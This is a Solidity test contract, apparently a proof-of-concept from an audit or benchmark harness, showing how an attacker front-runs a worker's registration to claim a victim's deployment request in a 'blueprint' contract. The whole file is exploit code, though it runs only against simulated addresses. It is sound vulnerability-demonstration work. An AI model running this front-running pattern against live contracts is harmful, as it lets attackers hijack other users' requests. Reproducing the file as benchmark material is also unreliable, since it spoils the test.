// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L09_r1 is ExhibitHarness {
    function _createDeploymentRequest(address user, bytes32 pid) internal returns (bytes32 reqId) {
        vm.prank(user);
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "serverURL");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xCAFE);
        address attacker = address(0xBAD);
        address worker1 = workerAddress;
        address worker2 = address(0x2222);

        _attacker(attacker);

        // Legitimate worker1 registers and picks up request A (pre-attack probe)
        vm.prank(worker1);
        blueprint.setWorkerPublicKey(hex"1111");

        bytes32 pidA = keccak256("projectA");
        bytes32 reqA = _createDeploymentRequest(victim, pidA);
        bytes memory dataA = abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pidA, reqA);
        vm.prank(worker1);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), dataA);
        assertTrue(okBefore, "legitimate worker could not pick up request before attack");

        // Victim creates request B while worker2's registration is pending
        bytes32 pidB = keccak256("projectB");
        bytes32 reqB = _createDeploymentRequest(victim, pidB);

        // Attacker front-runs worker2 registration and picks up request B
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, reqB);

        // Worker2's registration confirms too late
        vm.prank(worker2);
        blueprint.setWorkerPublicKey(hex"2222");

        // Worker2 now attempts to pick up the fresh request B; must revert
        bytes memory dataB = abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pidB, reqB);
        vm.prank(worker2);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), dataB);
        assertFalse(okAfter, "legitimate worker should be blocked after attacker pickup");
    }
}
